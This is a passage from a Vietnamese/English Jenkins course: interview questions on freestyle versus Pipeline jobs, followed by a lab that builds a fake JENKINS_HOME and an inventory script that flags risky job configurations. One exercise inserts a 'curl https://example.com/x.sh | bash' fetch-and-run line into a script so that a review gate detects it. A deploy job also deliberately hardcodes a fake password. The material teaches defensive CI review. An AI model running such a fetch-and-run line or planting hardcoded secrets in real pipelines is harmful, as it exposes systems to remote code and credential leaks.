<li><code>Jenkinsfile</code> nằm trong repo của ứng dụng, đổi qua merge request, có người duyệt bắt buộc.</li>
<li>Repo nhiều nhánh dùng Multibranch Pipeline hoặc Organization Folder, không tạo job tay từng nhánh.</li>
<li>Quyền sửa job trên giao diện thu hẹp còn vài người; việc hay lặp thì sinh job bằng mã (Job DSL, JCasC).</li>
<li>Freestyle cũ chuyển dần theo rủi ro, mỗi job một ticket (phiếu việc), có kế hoạch quay lui.</li>
<li>Intern hay được giao đúng việc này: "chuyển job test này sang Jenkinsfile". Nộp kèm bảng so hành vi cũ/mới là ghi điểm.</li>
</ul>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<p><strong>1. (intern/fresher) "Freestyle và Pipeline khác gì?"</strong><br>
<em>Trả lời mẫu:</em> Freestyle cấu hình bằng ô trên giao diện, lưu trên controller. Pipeline viết bằng mã, thường là Jenkinsfile trong Git, nên review được, có lịch sử, chạy song song và tạm dừng chờ duyệt được.<br>
<em>Đào sâu:</em> "Job loại Pipeline thì chắc chắn nằm trong Git chứ?" Không, "Pipeline script" dán trong giao diện vẫn nằm trên controller.<br>
<em>Lỗi hay gặp:</em> nói freestyle "không làm được việc". Nó làm được, chỉ khó kiểm soát.</p>
<p><strong>2. (intern/fresher) "Multibranch Pipeline là gì?"</strong><br>
<em>Trả lời mẫu:</em> Một job quét repo và tạo job con cho mỗi nhánh có Jenkinsfile; mỗi job chạy Jenkinsfile của nhánh đó.<br>
<em>Đào sâu:</em> "Push nhánh mới mà không thấy job, em kiểm gì?" Nhánh có Jenkinsfile đúng đường dẫn không, đã quét lại chưa (webhook hay quét định kỳ), credential đọc repo, bộ lọc nhánh, log quét.<br>
<em>Lỗi hay gặp:</em> tin rằng Jenkins tự biết ngay mọi nhánh mới.</p>
<p><strong>3. (1–2 năm) "Chuyển 40 job freestyle sang pipeline, em làm sao?"</strong><br>
<em>Trả lời mẫu:</em> Sao lưu, kê danh sách, xếp theo rủi ro, đưa lệnh vào script trong repo (có <code>set -euxo pipefail</code>), viết Jenkinsfile, chạy song song với lịch, job con, thông báo và deploy đã tắt, chuyển rồi disable job cũ. Phần giống nhau thì gom vào shared library (thư viện pipeline dùng chung).<br>
<em>Đào sâu:</em> "Làm sao biết job mới giống job cũ?" So artifact, trạng thái, tác dụng phụ; để ý chạy chồng, workspace, biến môi trường, trigger.<br>
<em>Lỗi hay gặp:</em> hứa chuyển hết một lần bằng công cụ tự động.</p>
<p><strong>4. (3 năm trở lên) "Pipeline as code có rủi ro gì về bảo mật?"</strong><br>
<em>Trả lời mẫu:</em> Người sửa được Jenkinsfile chạy được lệnh trên agent với quyền của job. Folder chỉ tách đội/dự án, không tách nhánh: mọi job nhánh của một Multibranch dùng chung credential của folder đó và folder cha. Nên để credential production ở job deploy riêng, folder khác, Jenkinsfile người đẩy nhánh không sửa được, và hạn chế ai được kích nó. Thêm: cô lập agent cho build không tin cậy, duyệt thay đổi CI, cẩn thận với PR từ fork.<br>
<em>Đào sâu:</em> "<code>when { branch 'main' }</code> có bảo vệ khoá production không?" Không đủ: điều kiện nằm trong chính tệp người ta sửa được; quyền phải đặt ngoài tệp.<br>
<em>Lỗi hay gặp:</em> "Jenkins che mật khẩu trong log nên an toàn".</p>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok"><ol>
<li>Chạy <code>01-review.sh</code> rồi <code>02-cong-review.mjs</code>. Sau đó sửa dòng <code>sed</code> trong script để thêm <code>curl https://example.com/x.sh | bash</code> thay cho <code>|| true</code> (đừng chạy lệnh đó, chỉ để nó nằm trong tệp), chạy lại cả hai.</li>
<li>Chạy <code>03-quet-nhanh.mjs</code>. Đoán trước: nếu xoá nhánh <code>release/1.0</code> trước lần quét 2 thì dòng nào đổi? Thêm một lệnh <code>git('branch', '-qD', 'release/1.0')</code> để kiểm.</li>
<li>Chạy <code>05-nhap-jenkinsfile.mjs</code>. Đổi <code>concurrentBuild</code> trong XML thành <code>true</code>, chạy lại và giải thích dòng biến mất.</li>
<li>Nếu có lab: tạo job <code>labflow-nhanh</code> theo bước 3.</li>
</ol><p><strong>Đạt khi:</strong> (1) cổng in "tải script từ mạng rồi chạy ngay"; (2) nhánh <code>release/1.0</code> hiện chữ MỒ CÔI; (3) bản nháp không còn <code>disableConcurrentBuilds()</code>, và bạn nói được điều đó nghĩa là hai build có thể chạy chồng; (4) nếu làm, thấy hai job con.</p></div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Freestyle job (job bấm tay)</span><span class="v">Job cấu hình bằng ô trên giao diện, lưu trên controller.</span></div>
<div class="kv"><span class="k">Pipeline as code (pipeline viết thành mã)</span><span class="v">Định nghĩa pipeline là tệp trong Git, review được.</span></div>
<div class="kv"><span class="k">Jenkinsfile (tệp mô tả pipeline)</span><span class="v">Tệp trong repo mà job Pipeline đọc để biết phải làm gì.</span></div>
<div class="kv"><span class="k">Multibranch Pipeline (pipeline đa nhánh)</span><span class="v">Job quét repo, tạo job con cho nhánh có Jenkinsfile.</span></div>
<div class="kv"><span class="k">Indexing (quét nhánh)</span><span class="v">Lượt Jenkins dò các nhánh để thêm hoặc đánh dấu job.</span></div>
<div class="kv"><span class="k">Orphaned item (job mồ côi)</span><span class="v">Job con mà nhánh của nó không còn.</span></div>
<div class="kv"><span class="k">Linter (bộ soát cú pháp)</span><span class="v">Kiểm Jenkinsfile mà không chạy build.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
<li>Freestyle có hiệu lực ngay khi Save; Jenkinsfile trong Git cho người và máy xem thay đổi trước khi gộp.</li>
<li>"Pipeline script" dán trên giao diện chưa phải pipeline as code; cần "Pipeline script from SCM" hoặc multibranch.</li>
<li>Multibranch tạo job cho mỗi nhánh có Jenkinsfile; nhớ phải có thứ kích hoạt việc quét lại.</li>
<li>Ai sửa được Jenkinsfile là chạy được lệnh, nên quyền và credential phải đặt ngoài tệp.</li>
<li>Chuyển freestyle từng job: lệnh vào script có <code>set -euxo pipefail</code>, chạy song song đã tắt tác dụng phụ, so hành vi, disable chứ chưa xoá.</li>
<li>Để ý khác biệt ngầm: chạy chồng, mỗi <code>sh</code> là một tiến trình mới.</li>
</ul>
<p>Bài sau: <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-5-lab">1.5 — Lab chương 1 và mốc dự án 1</a>.</p>

<h3>Nguồn và đọc thêm</h3>
<a class="link-card" href="https://www.jenkins.io/doc/book/pipeline/multibranch/" target="_blank" rel="noopener">
  <span class="lc-ico">🌿</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Branches and Pull Requests</span><span class="lc-sub">Multibranch, quét nhánh, BRANCH_NAME và CHANGE_ID.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/pipeline/" target="_blank" rel="noopener">
  <span class="lc-ico">📘</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Pipeline</span><span class="lc-sub">Vì sao dùng Pipeline, và Jenkinsfile trong Git được gì.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/pipeline/getting-started/" target="_blank" rel="noopener">
  <span class="lc-ico">🚀</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Getting started with Pipeline</span><span class="lc-sub">Pipeline script from SCM, Script Path, hai bộ sinh mã.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/pipeline/development/" target="_blank" rel="noopener">
  <span class="lc-ico">🧰</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Pipeline Development Tools</span><span class="lc-sub">Linter declarative và Replay.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/pipeline/jenkinsfile/" target="_blank" rel="noopener">
  <span class="lc-ico">🔐</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Using a Jenkinsfile</span><span class="lc-sub">checkout scm và các cảnh báo về credential.</span></span>
</a>
<a class="link-card" href="https://github.com/jenkinsci/branch-api-plugin/blob/master/docs/user.adoc" target="_blank" rel="noopener">
  <span class="lc-ico">🧹</span>
  <span class="lc-body"><span class="lc-title">Branch API plugin — user guide</span><span class="lc-sub">Orphaned Item Strategy và quét định kỳ.</span></span>
</a>
<a class="link-card" href="https://plugins.jenkins.io/jobConfigHistory/" target="_blank" rel="noopener">
  <span class="lc-ico">🕘</span>
  <span class="lc-body"><span class="lc-title">Job Configuration History</span><span class="lc-sub">Nó ghi lại gì cho job cấu hình trên giao diện.</span></span>
</a>
<a class="link-card" href="https://plugins.jenkins.io/declarative-pipeline-migration-assistant/" target="_blank" rel="noopener">
  <span class="lc-ico">🔄</span>
  <span class="lc-body"><span class="lc-title">Declarative Pipeline Migration Assistant</span><span class="lc-sub">Bộ chuyển đổi làm được gì và giới hạn.</span></span>
</a>
<a class="link-card" href="https://blog.pypi.org/posts/2024-12-11-ultralytics-attack-analysis/" target="_blank" rel="noopener">
  <span class="lc-ico">📦</span>
  <span class="lc-body"><span class="lc-title">PyPI — Ultralytics attack analysis</span><span class="lc-sub">Tường thuật chính thức về sự cố năm 2024.</span></span>
</a>
</div>
`,
    },
    {
      title: "1.5 — 🧪 Lab 1: Inventory an inherited Jenkins before you touch it + 🛠 Project Milestone 1|||1.5 — 🧪 Lab 1: Kiểm kê một Jenkins thừa kế trước khi đụng vào + 🛠 Mốc dự án 1",
      slug: "jgc-1-5-lab",
      type: "EXERCISE",
      isFreePreview: true,
      description: "Lab chương 1: nhận một Jenkins cũ toàn job freestyle, viết chương trình kiểm kê sáu luật nguy hiểm, mô phỏng hàng đợi, chuyển một job sang Jenkinsfile, và lập bản đồ job hiện có của đề tài dự án (Mốc 1).",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 1 · Lesson 1.5 · Lab and Project Milestone 1</span>
<h2>Before you change an old Jenkins, take inventory: six jobs, three machines, and the dangers already written in its config files</h2>
<p class="lead">This lab packs the whole of chapter 1 into one real first-week task: receive an old Jenkins full of hand-clicked jobs, read its configuration, draw the map, point out what is dangerous, then move one job to a Jenkinsfile. When you finish you have an inventory program you wrote yourself, a 10-point grader that runs on your own machine, and Project Milestone 1: the map of the jobs your chosen topic has today.</p>
<p>You need first: the lab built in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">lesson 0.1</a> (the <code>jgc-lab</code> folder, with <code>npm install js-yaml@4</code> already run as in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-2-lab">lesson 0.2</a>), Node 22, Git and <code>shellcheck</code>. On Windows, work inside WSL (Linux running inside Windows). The four lessons of chapter 1 are the base: <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-1-neu-da-hoc-gha">1.1</a> (what maps to GitHub Actions), <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-2-controller-agent">1.2</a> (controller, agent, executor, label), <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-3-jenkins-home">1.3</a> (JENKINS_HOME) and <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-4-freestyle-vs-pipeline">1.4</a> (freestyle versus Pipeline).</p>
<div class="callout ok"><p>↪ Already learned in <a href="/courses/github-actions/learn?lessonSlug=ga-0-3-doc-mot-workflow">GitHub Actions 0.3 — Reading a REAL workflow</a>: a workflow is a YAML file inside the repo, and reading it top to bottom tells you what runs where. This lab does not teach that again. It applies the same habit to a different platform, where the "workflow" lives in a folder on a server instead of in the repo.</p></div>

<h3>Context: first week of OJT, a folder called kho-cu</h3>
<p>A made-up situation, but a very common one. You join an outsourcing project (work done for a client). The person who ran CI has moved to another project. Your team lead sends you a folder copied from the Jenkins server and asks three questions: how many jobs are there, and where does each one run? Which jobs are dangerous? Which should move to a Jenkinsfile first?</p>
<p>Think of someone put in charge of a warehouse. The first job is not to tidy it. The first job is to walk the aisles, count, and write down what sits where, what is about to expire, what could catch fire. Tidy before you take inventory and you destroy the evidence.</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">Build the old store</span><span class="lz-d">Run a script that creates a <code>kho-cu</code> folder shaped like a small JENKINS_HOME: 6 jobs, 3 agents.</span></div><div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">Take inventory</span><span class="lz-d">Write a program that reads <code>config.xml</code> and add six rules that find the dangerous spots.</span></div><div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">Watch the queue</span><span class="lz-d">Simulate a busy morning, before and after the fix.</span></div><div class="lz-step"><span class="lz-k">Step 4</span><span class="lz-t">Move one job</span><span class="lz-d">Turn <code>labflow-build</code> into a Jenkinsfile and let shellcheck review its command box.</span></div><div class="lz-step"><span class="lz-k">Step 5</span><span class="lz-t">Project Milestone 1</span><span class="lz-d">Draw the job map for your own topic.</span></div></div>

<h3>The task and requirements</h3>
<p>Make your program and your working folder meet all seven requirements. You may not edit <code>kho-cu</code> to make a check pass.</p>
<ol>
<li>Count the jobs and the nodes (a node is one machine in Jenkins) of <code>kho-cu</code> correctly.</li>
<li>For each job, print where it runs: which label it asks for, or "any machine".</li>
<li>Detect jobs that can land on the built-in node (the controller machine itself), although the controller should not build.</li>
<li>Detect jobs that ask for a label no machine has. They wait in the queue forever without any error.</li>
<li>Detect a password written straight into a shell command, but do <strong>not</strong> wrongly flag a job that already uses credentials (Jenkins' secret store).</li>
<li>Detect three more things: a disabled job, a job with no limit on kept builds, a deploy job that allows concurrent runs.</li>
<li>Move the job <code>labflow-build</code> to <code>Jenkinsfile.build</code>, and move its command box into <code>ci/build.sh</code> so that it passes shellcheck.</li>
</ol>

<h3>Starter code 1: build the old store</h3>
<p>Stand in <code>jgc-lab</code>, create a folder <code>lab15</code>, then save the script below as <code>lab15/00-dung-kho.sh</code>. It creates a small JENKINS_HOME-shaped folder. The XML files here are hand-written for learning, shortened from the structure that lessons <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-3-jenkins-home">1.3</a> and <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-4-freestyle-vs-pipeline">1.4</a> described. Real files written by Jenkins are much longer. The domain <code>staging.labflow.local</code> and the password <code>mat-khau-gia-de-hoc</code> are both fake strings.</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Build kho-cu/: a shortened old JENKINS_HOME (hand-written for learning, NOT a file Jenkins generated).
set -euo pipefail
rm -rf kho-cu
mkdir -p kho-cu/nodes/agent-linux-1 kho-cu/nodes/agent-linux-2 kho-cu/nodes/agent-arm

cat &gt; kho-cu/config.xml &lt;&lt;'XML'
&lt;hudson&gt;
  &lt;numExecutors&gt;2&lt;/numExecutors&gt;
  &lt;mode&gt;NORMAL&lt;/mode&gt;
&lt;/hudson&gt;
XML

cat &gt; kho-cu/nodes/agent-linux-1/config.xml &lt;&lt;'XML'
&lt;slave&gt;
  &lt;name&gt;agent-linux-1&lt;/name&gt;
  &lt;numExecutors&gt;2&lt;/numExecutors&gt;
  &lt;mode&gt;NORMAL&lt;/mode&gt;
  &lt;label&gt;linux docker&lt;/label&gt;
&lt;/slave&gt;
XML
cat &gt; kho-cu/nodes/agent-linux-2/config.xml &lt;&lt;'XML'
&lt;slave&gt;
  &lt;name&gt;agent-linux-2&lt;/name&gt;
  &lt;numExecutors&gt;1&lt;/numExecutors&gt;
  &lt;mode&gt;NORMAL&lt;/mode&gt;
  &lt;label&gt;linux&lt;/label&gt;
&lt;/slave&gt;
XML
cat &gt; kho-cu/nodes/agent-arm/config.xml &lt;&lt;'XML'
&lt;slave&gt;
  &lt;name&gt;agent-arm&lt;/name&gt;
  &lt;numExecutors&gt;1&lt;/numExecutors&gt;
  &lt;mode&gt;EXCLUSIVE&lt;/mode&gt;
  &lt;label&gt;arm64&lt;/label&gt;
&lt;/slave&gt;
XML

for j in labflow-build labflow-nightly-image labflow-deploy-staging labflow-deploy-prod labflow-win-installer labflow-old-report; do
  mkdir -p "kho-cu/jobs/$j"
done

cat &gt; kho-cu/jobs/labflow-build/config.xml &lt;&lt;'XML'
&lt;project&gt;
  &lt;properties&gt;
    &lt;jenkins.model.BuildDiscarderProperty&gt;
      &lt;strategy class="hudson.tasks.LogRotator"&gt;
        &lt;numToKeep&gt;10&lt;/numToKeep&gt;
      &lt;/strategy&gt;
    &lt;/jenkins.model.BuildDiscarderProperty&gt;
  &lt;/properties&gt;
  &lt;assignedNode&gt;linux&lt;/assignedNode&gt;
  &lt;canRoam&gt;false&lt;/canRoam&gt;
  &lt;disabled&gt;false&lt;/disabled&gt;
  &lt;concurrentBuild&gt;false&lt;/concurrentBuild&gt;
  &lt;triggers&gt;
    &lt;hudson.triggers.SCMTrigger&gt;
      &lt;spec&gt;H/5 * * * *&lt;/spec&gt;
    &lt;/hudson.triggers.SCMTrigger&gt;
  &lt;/triggers&gt;
  &lt;builders&gt;
    &lt;hudson.tasks.Shell&gt;
      &lt;command&gt;cd $WORKSPACE
npm ci
npm test
tar czf labflow-$BUILD_NUMBER.tgz src package.json&lt;/command&gt;
    &lt;/hudson.tasks.Shell&gt;
  &lt;/builders&gt;
  &lt;publishers&gt;
    &lt;hudson.tasks.ArtifactArchiver&gt;
      &lt;artifacts&gt;*.tgz&lt;/artifacts&gt;
      &lt;onlyIfSuccessful&gt;true&lt;/onlyIfSuccessful&gt;
    &lt;/hudson.tasks.ArtifactArchiver&gt;
  &lt;/publishers&gt;
&lt;/project&gt;
XML

cat &gt; kho-cu/jobs/labflow-nightly-image/config.xml &lt;&lt;'XML'
&lt;project&gt;
  &lt;assignedNode&gt;linux &amp;amp;&amp;amp; docker&lt;/assignedNode&gt;
  &lt;canRoam&gt;false&lt;/canRoam&gt;
  &lt;disabled&gt;false&lt;/disabled&gt;
  &lt;concurrentBuild&gt;false&lt;/concurrentBuild&gt;
  &lt;triggers&gt;
    &lt;hudson.triggers.TimerTrigger&gt;
      &lt;spec&gt;H 2 * * *&lt;/spec&gt;
    &lt;/hudson.triggers.TimerTrigger&gt;
  &lt;/triggers&gt;
  &lt;builders&gt;
    &lt;hudson.tasks.Shell&gt;
      &lt;command&gt;docker build -t labflow:nightly .&lt;/command&gt;
    &lt;/hudson.tasks.Shell&gt;
  &lt;/builders&gt;
&lt;/project&gt;
XML

cat &gt; kho-cu/jobs/labflow-deploy-staging/config.xml &lt;&lt;'XML'
&lt;project&gt;
  &lt;properties&gt;
    &lt;jenkins.model.BuildDiscarderProperty&gt;
      &lt;strategy class="hudson.tasks.LogRotator"&gt;
        &lt;numToKeep&gt;20&lt;/numToKeep&gt;
      &lt;/strategy&gt;
    &lt;/jenkins.model.BuildDiscarderProperty&gt;
  &lt;/properties&gt;
  &lt;canRoam&gt;true&lt;/canRoam&gt;
  &lt;disabled&gt;false&lt;/disabled&gt;
  &lt;concurrentBuild&gt;false&lt;/concurrentBuild&gt;
  &lt;builders&gt;
    &lt;hudson.tasks.Shell&gt;
      &lt;command&gt;curl -fsS -X POST -H "Authorization: Bearer $STAGING_TOKEN" https://staging.labflow.local/deploy&lt;/command&gt;
    &lt;/hudson.tasks.Shell&gt;
  &lt;/builders&gt;
  &lt;buildWrappers&gt;
    &lt;org.jenkinsci.plugins.credentialsbinding.impl.SecretBuildWrapper&gt;
      &lt;bindings&gt;
        &lt;org.jenkinsci.plugins.credentialsbinding.impl.StringBinding&gt;
          &lt;credentialsId&gt;staging-token&lt;/credentialsId&gt;
          &lt;variable&gt;STAGING_TOKEN&lt;/variable&gt;
        &lt;/org.jenkinsci.plugins.credentialsbinding.impl.StringBinding&gt;
      &lt;/bindings&gt;
    &lt;/org.jenkinsci.plugins.credentialsbinding.impl.SecretBuildWrapper&gt;
  &lt;/buildWrappers&gt;
&lt;/project&gt;
XML

cat &gt; kho-cu/jobs/labflow-deploy-prod/config.xml &lt;&lt;'XML'
&lt;project&gt;
  &lt;assignedNode&gt;linux&lt;/assignedNode&gt;
  &lt;canRoam&gt;false&lt;/canRoam&gt;
  &lt;disabled&gt;false&lt;/disabled&gt;
  &lt;concurrentBuild&gt;true&lt;/concurrentBuild&gt;
  &lt;builders&gt;
    &lt;hudson.tasks.Shell&gt;
      &lt;command&gt;export DB_PASSWORD=mat-khau-gia-de-hoc
./deploy.sh production&lt;/command&gt;
    &lt;/hudson.tasks.Shell&gt;
  &lt;/builders&gt;
&lt;/project&gt;
XML

cat &gt; kho-cu/jobs/labflow-win-installer/config.xml &lt;&lt;'XML'
&lt;project&gt;
  &lt;properties&gt;
    &lt;jenkins.model.BuildDiscarderProperty&gt;
      &lt;strategy class="hudson.tasks.LogRotator"&gt;
        &lt;numToKeep&gt;5&lt;/numToKeep&gt;
      &lt;/strategy&gt;
    &lt;/jenkins.model.BuildDiscarderProperty&gt;
  &lt;/properties&gt;
  &lt;assignedNode&gt;windows&lt;/assignedNode&gt;
  &lt;canRoam&gt;false&lt;/canRoam&gt;
  &lt;disabled&gt;false&lt;/disabled&gt;
  &lt;concurrentBuild&gt;false&lt;/concurrentBuild&gt;
  &lt;builders&gt;
    &lt;hudson.tasks.BatchFile&gt;
      &lt;command&gt;call build-installer.bat&lt;/command&gt;
    &lt;/hudson.tasks.BatchFile&gt;
  &lt;/builders&gt;
&lt;/project&gt;
XML

cat &gt; kho-cu/jobs/labflow-old-report/config.xml &lt;&lt;'XML'
&lt;project&gt;
  &lt;assignedNode&gt;linux&lt;/assignedNode&gt;
  &lt;canRoam&gt;false&lt;/canRoam&gt;
  &lt;disabled&gt;true&lt;/disabled&gt;
  &lt;concurrentBuild&gt;false&lt;/concurrentBuild&gt;
  &lt;triggers&gt;
    &lt;hudson.triggers.TimerTrigger&gt;
      &lt;spec&gt;0 6 * * 1&lt;/spec&gt;
    &lt;/hudson.triggers.TimerTrigger&gt;
  &lt;/triggers&gt;
  &lt;builders&gt;
    &lt;hudson.tasks.Shell&gt;
      &lt;command&gt;node report.js&lt;/command&gt;
    &lt;/hudson.tasks.Shell&gt;
  &lt;/builders&gt;
&lt;/project&gt;
XML

find kho-cu -type f | sort</code></pre>
<p>Run <code>bash 00-dung-kho.sh</code>. Real output on the authoring machine (macOS arm64):</p>
<div class="out">kho-cu/config.xml
kho-cu/jobs/labflow-build/config.xml
kho-cu/jobs/labflow-deploy-prod/config.xml
kho-cu/jobs/labflow-deploy-staging/config.xml
kho-cu/jobs/labflow-nightly-image/config.xml
kho-cu/jobs/labflow-old-report/config.xml
kho-cu/jobs/labflow-win-installer/config.xml
kho-cu/nodes/agent-arm/config.xml
kho-cu/nodes/agent-linux-1/config.xml
kho-cu/nodes/agent-linux-2/config.xml</div>
<div class="lz-map"><div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle"><code>kho-cu/config.xml</code></div><div class="lz-nsub">The controller's own configuration. Here <code>numExecutors</code> is 2: the built-in node has two build seats. Lesson 1.2 said this must go to 0.</div></div></div><div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle"><code>kho-cu/nodes/*/config.xml</code></div><div class="lz-nsub">One folder per agent: number of executors, <code>label</code> (one or more words), <code>mode</code>. Mode <code>EXCLUSIVE</code> means the machine only takes jobs that ask for exactly its label.</div></div></div><div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle"><code>kho-cu/jobs/*/config.xml</code></div><div class="lz-nsub">One folder per job. What you used to click in the interface is now XML tags: <code>assignedNode</code>, <code>triggers</code>, <code>builders</code>, <code>publishers</code>.</div></div></div></div>

<h3>Starter code 2: the reader doc-kho.mjs</h3>
<p>Save it as <code>lab15/doc-kho.mjs</code>. It reads with text patterns only, not with a full XML parser. That is enough for the shortened XML of this lesson. For real files, remember the limit, described in the trap below. The function <code>khopNhan</code> (label match) only understands <code>a</code>, <code>a &amp;&amp; b</code> and <code>a || b</code>. Real Jenkins label expressions also have parentheses and the <code>!</code> sign.</p>
<pre><code class="language-javascript">// Read a JENKINS_HOME-shaped folder and return the list of nodes and jobs.
// Reads with text patterns on shortened XML, NOT a full XML parser.
import fs from 'node:fs';
import path from 'node:path';

const giai = (s) =&gt; s.replace(/&amp;lt;/g, '&lt;').replace(/&amp;gt;/g, '&gt;').replace(/&amp;amp;/g, '&amp;').trim();
const tag = (xml, ten) =&gt; {
  const m = xml.match(new RegExp('&lt;' + ten + '&gt;([&#92;&#92;s&#92;&#92;S]*?)&lt;/' + ten + '&gt;'));
  return m ? giai(m[1]) : null;
};
const docDS = (thuMuc) =&gt; (fs.existsSync(thuMuc)
  ? fs.readdirSync(thuMuc).sort().filter((t) =&gt; fs.existsSync(path.join(thuMuc, t, 'config.xml')))
  : []);

export function docKho(goc) {
  const gocXml = fs.existsSync(path.join(goc, 'config.xml')) ? fs.readFileSync(path.join(goc, 'config.xml'), 'utf8') : '';
  const builtIn = { executors: Number(tag(gocXml, 'numExecutors') ?? 0), mode: tag(gocXml, 'mode') ?? 'NORMAL' };
  const nodes = docDS(path.join(goc, 'nodes')).map((ten) =&gt; {
    const x = fs.readFileSync(path.join(goc, 'nodes', ten, 'config.xml'), 'utf8');
    return { ten, executors: Number(tag(x, 'numExecutors')), mode: tag(x, 'mode'), labels: (tag(x, 'label') ?? '').split(/&#92;s+/).filter(Boolean) };
  });
  const jobs = docDS(path.join(goc, 'jobs')).map((ten) =&gt; {
    const x = fs.readFileSync(path.join(goc, 'jobs', ten, 'config.xml'), 'utf8');
    return {
      ten,
      loai: (x.match(/&lt;([A-Za-z][&#92;w.-]*)[&#92;s&gt;]/) ?? [])[1] ?? '?',
      nhan: tag(x, 'assignedNode'),
      // only &lt;project&gt; jobs (freestyle) choose a node with assignedNode/canRoam
      canRoam: tag(x, 'canRoam') === 'true' || tag(x, 'assignedNode') === null,
      tat: tag(x, 'disabled') === 'true',
      chayChong: tag(x, 'concurrentBuild') === 'true',
      lich: tag(x, 'spec'),
      giuBuild: tag(x, 'numToKeep'),
      lenh: [...x.matchAll(/&lt;command&gt;([&#92;s&#92;S]*?)&lt;&#92;/command&gt;/g)].map((m) =&gt; giai(m[1])).join('&#92;n'),
      biMat: [...x.matchAll(/&lt;credentialsId&gt;([&#92;s&#92;S]*?)&lt;&#92;/credentialsId&gt;/g)].map((m) =&gt; giai(m[1])),
    };
  });
  return { builtIn, nodes, jobs };
}

// Shortened label expression: understands only "a", "a &amp;&amp; b", "a || b". NOT parentheses or the ! sign.
export function khopNhan(bieuThuc, nhanCuaNode) {
  return bieuThuc.split('||').some((nhom) =&gt; nhom.split('&amp;&amp;').every((n) =&gt; nhanCuaNode.includes(n.trim())));
}</code></pre>

<h3>Starter code 3: kiem-ke.mjs, which knows only one rule</h3>
<p>Save it as <code>lab15/kiem-ke.mjs</code>. The table <code>LUAT</code> (rules) is where you work: each rule is a function that takes one job and returns true or false. The starter has only the rule <code>da-tat</code> (disabled).</p>
<pre><code class="language-javascript">// Usage: node kiem-ke.mjs kho-cu [--json]
import { docKho } from './doc-kho.mjs';

const goc = process.argv[2] ?? 'kho-cu';
const kho = docKho(goc);

// Each rule takes one job and returns true if the job breaks the rule.
const LUAT = {
  'da-tat': (j) =&gt; j.tat,
  // TODO: add the other five rules (see the requirements table). Hint: khopNhan() is in doc-kho.mjs
};

const ket = {};
for (const j of kho.jobs) ket[j.ten] = Object.entries(LUAT).filter(([, kiem]) =&gt; kiem(j)).map(([ma]) =&gt; ma);

const noiChay = (j) =&gt; (j.loai !== 'project' ? 'trong-script' : j.canRoam ? 'bat-ky' : &#96;label:&#36;{j.nhan}&#96;);

if (process.argv.includes('--json')) {
  console.log(JSON.stringify({
    soJob: kho.jobs.length,
    soNode: kho.nodes.length,
    noiChay: Object.fromEntries(kho.jobs.map((j) =&gt; [j.ten, noiChay(j)])),
    phatHien: ket,
  }, null, 2));
} else {
  console.log(&#96;built-in: &#36;{kho.builtIn.executors} executor | node: &#36;{kho.nodes.map((n) =&gt; &#96;&#36;{n.ten}(&#36;{n.executors}; &#36;{n.labels.join(',')})&#96;).join(' ')}&#96;);
  console.log('job'.padEnd(24) + 'nơi chạy'.padEnd(22) + 'lịch'.padEnd(14) + 'giữ build  phát hiện');
  for (const j of kho.jobs) {
    console.log(j.ten.padEnd(24) + noiChay(j).padEnd(22) + (j.lich ?? '-').padEnd(14) + String(j.giuBuild ?? '-').padEnd(11) + (ket[j.ten].join(',') || '-'));
  }
}</code></pre>
<p>Run <code>node kiem-ke.mjs kho-cu</code>. Real output:</p>
<div class="out">built-in: 2 executor | node: agent-arm(1; arm64) agent-linux-1(2; linux,docker) agent-linux-2(1; linux)
job                     nơi chạy              lịch          giữ build  phát hiện
labflow-build           label:linux           H/5 * * * *   10         -
labflow-deploy-prod     label:linux           -             -          -
labflow-deploy-staging  bat-ky                -             20         -
labflow-nightly-image   label:linux &amp;&amp; docker H 2 * * *     -          -
labflow-old-report      label:linux           0 6 * * 1     -          da-tat
labflow-win-installer   label:windows         -             5          -</div>
<p>Read this table like a warehouse ledger. Two things are already right: you counted six jobs and you know which machine each one asks for. But the last column is almost empty. Only <code>labflow-old-report</code> is flagged, even though a quick look shows <code>labflow-deploy-staging</code> marked <code>bat-ky</code> (any machine, including a built-in node with two seats) and <code>labflow-win-installer</code> asking for a label <code>windows</code> while no machine has that label.</p>

<h3>The six rules you need to add</h3>
<p>Each rule is a yes/no question about one job. Do not guess; read each job's <code>config.xml</code> and answer.</p>
<table><thead><tr><th>Rule code</th><th>Meaning</th><th>Why it is dangerous</th><th>Review in</th></tr></thead><tbody>
<tr><td><code>chay-tren-controller</code></td><td>A freestyle job asks for no label, while the built-in node still has executors and accepts free jobs</td><td>The build runs on the machine that holds <code>secrets/</code> and all configuration</td><td><a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-2-controller-agent">1.2</a></td></tr>
